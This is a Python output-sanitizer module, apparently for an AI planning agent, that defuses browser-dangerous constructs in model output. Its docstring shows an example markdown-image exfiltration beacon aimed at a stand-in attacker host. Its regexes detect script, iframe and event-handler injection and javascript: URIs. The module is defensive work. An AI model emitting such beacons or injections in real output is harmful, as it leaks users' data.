"""
Output sanitizer — defends the (future) HTML/web rendering surface.

The terminal CLI renders plans with Rich, which does not execute embedded HTML
or auto-load remote images, so today this module is unused on the hot path. It
exists so that the moment the `src/api/` HTTP layer ships a browser-facing
response, every user-visible string passes through here first.

It neutralizes the data-exfiltration and stored-injection vectors that the
inbound CyberAgent regex does NOT cover for a browser context (Finding 5.1 /
LLM05 — Improper Output Handling):

  • Auto-loading markdown images  ![alt](http://attacker/x?d=<secrets>)  → defused
    (an <img> beacons out the moment it renders, exfiltrating page content).
  • javascript: / data: / vbscript: URIs in links and images.
  • Raw <script>/<iframe>/<object>/<embed> and inline on*= event handlers.

It is deliberately conservative: it defuses dangerous constructs but preserves
ordinary markdown (headings, bold, lists, safe http(s) links), so a sanitized
plan still reads correctly.
"""

from __future__ import annotations

import re

# ![alt](uri "title")  — markdown image. Auto-loads on render → exfil beacon.
# Converted to a non-loading link so the alt text + URL stay visible but inert.
_MD_IMAGE_RE = re.compile(r"!\[([^\]]*)\]\(([^)]*)\)")

# Dangerous URI schemes anywhere a link/image target may appear.
_DANGEROUS_URI_RE = re.compile(r"(?i)\b(?:javascript|data|vbscript)\s*:")

# Raw dangerous HTML elements.
_HTML_TAG_RE = re.compile(
    r"(?is)<\s*/?\s*(?:script|iframe|object|embed|link|meta|style)\b[^>]*>"
)

# Inline event handlers (onerror=, onclick=, ...).
_EVENT_HANDLER_RE = re.compile(r"(?i)\bon\w+\s*=\s*(['\"]).*?\1")


def sanitize_for_web(text: str) -> str:
    """
    Return *text* with browser-dangerous constructs defused.

    Safe to call on any user-visible string before it is sent to an HTML client.
    Returns the input unchanged when it contains nothing dangerous.
    """
    if not text:
        return text

    # Markdown images → inert links (kills auto-loading exfil beacons).
    cleaned = _MD_IMAGE_RE.sub(r"[image: \1](\2)", text)

    # Dangerous URI schemes → blocked marker.
    cleaned = _DANGEROUS_URI_RE.sub("[blocked-uri:]", cleaned)

    # Raw dangerous HTML elements.
    cleaned = _HTML_TAG_RE.sub("[blocked-html]", cleaned)

    # Inline event handlers.
    cleaned = _EVENT_HANDLER_RE.sub("[blocked-handler]", cleaned)

    return cleaned
